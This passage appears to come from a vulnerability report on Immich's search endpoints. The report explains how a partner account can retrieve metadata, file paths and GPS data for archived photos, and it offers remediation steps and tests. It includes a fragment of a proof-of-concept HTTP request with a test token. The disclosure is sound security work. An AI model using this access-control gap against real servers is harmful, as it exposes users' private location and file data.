Host: 127.0.0.1:21680
x-immich-user-token: LnBsJJKmJnbZupKSTtLFpYM3lVB8eTbf39QAF2Y
```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 2

[]
```

## Impact

A partner receives metadata for assets the sharer deliberately archived, even though the partner timeline, the timeline bucket API and direct asset access all exclude them. The exposed fields include the on-disk path (`originalPath`, which reveals the storage layout and owner UUID), the original filename, checksum, thumbhash, capture time, EXIF, a free-text description, and precise GPS coordinates with reverse-geocoded city/state/country. This allows a partner to enumerate hidden photos, infer where they were taken, fingerprint files, and correlate them against other copies. The media bytes themselves are not exposed.

The affected relationship is the standard family/friend partner share (the sharer adds the partner; the partner enables `inTimeline`). The invariant is user-visible: the timeline endpoint returns "Only non-archived, non-trashed, non-favorited, non-locked assets can be requested for other users" when the same archive request is made through it.

## Why this is a fix omission rather than intended behavior

The project has treated exactly this exposure as a bug in every other partner-facing path:

- PR #9750 (merged 2024-05-25, "fix(server): partner can view archived assets") blocked direct access to archived partner assets.
- PR #3695 (2023, "disable partner's archive access") and the partner-sharing description state that archived assets are not shared.
- GHSA-j722-3hvf-c9vr (published 2026-11-10) fixed the same archive disclosure through `GET /api/timeline/bucket`.
- GHSA-hv27-723h-qfjq (published 2026-10-19) fixed the same archive GPS disclosure through `GET /api/map/markers`.
- GHSA-v7v2-63g5-gwf7 and GHSA-3mh5-gqfm-phgj fixed the equivalent omission for `locked` assets in `GET /api/timeline/bucket` and `POST /api/search/statistics`, showing that the search endpoints are expected to enforce the same boundary.

For the legacy search builder, the same issue was proposed in PR #12317 (2024-09-04, "searching for archived files shows partner's archived"); that PR was closed unmerged in 2024-11-20 and the search path never received the guard. The v3 structured search API added later repeats the omission in new code, and `statistics`, `random` and `large-assets` were never covered at all.

## Suggested remediation

Apply the timeline invariant to the search universe and to the two builders:

- In `getUserIdsToSearch()`, do not include partner IDs for search callers unless the effective visibility is `timeline` (non-archived, non-trashed, non-favorited, non-locked), or return the partner IDs separately and require an explicit `visibility === timeline` opt-in for cross-user results.
- In `searchAssetBuilderLegacy` and `searchAssetBuilder`, for rows whose `ownerId != viewingUserId`, require `visibility = timeline` and `isArchived = false`, `isTrashed = false`, `isFavorite = false`/null, and exclude `locked` (the timeline check already encodes these conditions).
- Cover all consumers: `searchMetadata` legacy and v3, `searchStatistics` legacy and v3, `searchRandom`, `searchLargeAssets` and `searchSmart`.
- Add regression tests that create a partner, archive an asset, and assert that every search endpoint returns no partner-owned archived rows while the owner still sees them.

The same rule should be added to any future search endpoint that accepts a partner-expanded owner set.